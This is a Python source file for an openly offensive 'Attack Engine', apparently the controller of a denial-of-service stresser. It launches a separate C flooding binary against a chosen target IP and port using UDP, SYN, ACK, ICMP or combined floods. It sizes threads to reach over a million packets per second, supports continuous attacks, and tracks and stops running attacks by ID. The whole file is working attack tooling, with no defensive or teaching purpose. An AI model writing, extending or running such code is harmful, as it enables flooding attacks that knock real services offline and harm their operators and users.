#!/usr/bin/env python3
"""
Attack Engine - Calls C binary for high performance attacks (1M+ PPS)
Author: NEUTRONNNN_KILLER
"""

import subprocess
import threading
import time
import os
import signal
from typing import Dict, Optional

class AttackEngine:
    def __init__(self, binary_path="./neutron_killer"):
        self.binary_path = binary_path
        self.active_attacks: Dict[str, subprocess.Popen] = {}
        self.active_attacks_info: Dict[str, dict] = {}
        
        # Make binary executable if exists
        if os.path.exists(binary_path):
            os.chmod(binary_path, 0o755)
    
    def calculate_threads_for_pps(self, target_pps: int) -> int:
        """Calculate required threads for target PPS (each thread ~125k PPS)"""
        pps_per_thread = 125000
        threads = max(2, (target_pps + pps_per_thread - 1) // pps_per_thread)
        return min(threads, 64)
    
    def execute_attack(self, attack_id: str, target_ip: str, target_port: int,
                      duration: int, threads: int = 12, method: int = 0) -> bool:
        """Execute attack using C binary"""
        
        # Validate duration
        if duration < 0:
            duration = 0  # 0 means continuous
        
        # Build command
        cmd = [
            self.binary_path,
            target_ip,
            str(target_port),
            str(duration),
            str(threads),
            str(method)
        ]
        
        try:
            # Start attack process
            if hasattr(os, 'setsid'):
                process = subprocess.Popen(cmd, preexec_fn=os.setsid)
            else:
                process = subprocess.Popen(cmd)
            
            self.active_attacks[attack_id] = process
            self.active_attacks_info[attack_id] = {
                "target_ip": target_ip,
                "target_port": target_port,
                "duration": duration,
                "threads": threads,
                "method": method,
                "started_at": time.time()
            }
            
            # Monitor thread to clean up when process ends
            def monitor():
                process.wait()
                if attack_id in self.active_attacks:
                    del self.active_attacks[attack_id]
                if attack_id in self.active_attacks_info:
                    del self.active_attacks_info[attack_id]
            
            threading.Thread(target=monitor, daemon=True).start()
            return True
            
        except Exception as e:
            print(f"Attack failed: {e}")
            return False
    
    def stop_attack(self, attack_id: str) -> bool:
        """Stop specific attack"""
        if attack_id in self.active_attacks:
            try:
                process = self.active_attacks[attack_id]
                if hasattr(os, 'killpg'):
                    # Kill entire process group
                    os.killpg(os.getpgid(process.pid), signal.SIGTERM)
                else:
                    process.terminate()
                
                # Wait a bit then force kill if needed
                time.sleep(0.5)
                if process.poll() is None:
                    if hasattr(os, 'killpg'):
                        os.killpg(os.getpgid(process.pid), signal.SIGKILL)
                    else:
                        process.kill()
                
                del self.active_attacks[attack_id]
                del self.active_attacks_info[attack_id]
                return True
            except Exception as e:
                print(f"Error stopping attack: {e}")
                return False
        return False
    
    def stop_all_attacks(self) -> int:
        """Stop all active attacks"""
        count = 0
        for attack_id in list(self.active_attacks.keys()):
            if self.stop_attack(attack_id):
                count += 1
        return count
    
    def get_active_attacks(self) -> Dict:
        """Get list of active attacks with info"""
        attacks = {}
        for attack_id, info in self.active_attacks_info.items():
            elapsed = time.time() - info["started_at"]
            remaining = max(0, info["duration"] - elapsed) if info["duration"] > 0 else 0
            attacks[attack_id] = {
                "status": "running",
                "target": f"{info['target_ip']}:{info['target_port']}",
                "duration": info["duration"],
                "remaining": remaining if info["duration"] > 0 else "continuous",
                "threads": info["threads"],
                "method": ["UDP", "SYN", "ACK", "ICMP", "ALL"][info["method"]],
                "elapsed_seconds": int(elapsed)
            }
        return attacks
    
    def is_running(self, attack_id: str) -> bool:
        """Check if attack is still running"""
        if attack_id in self.active_attacks:
            return self.active_attacks[attack_id].poll() is None
        return False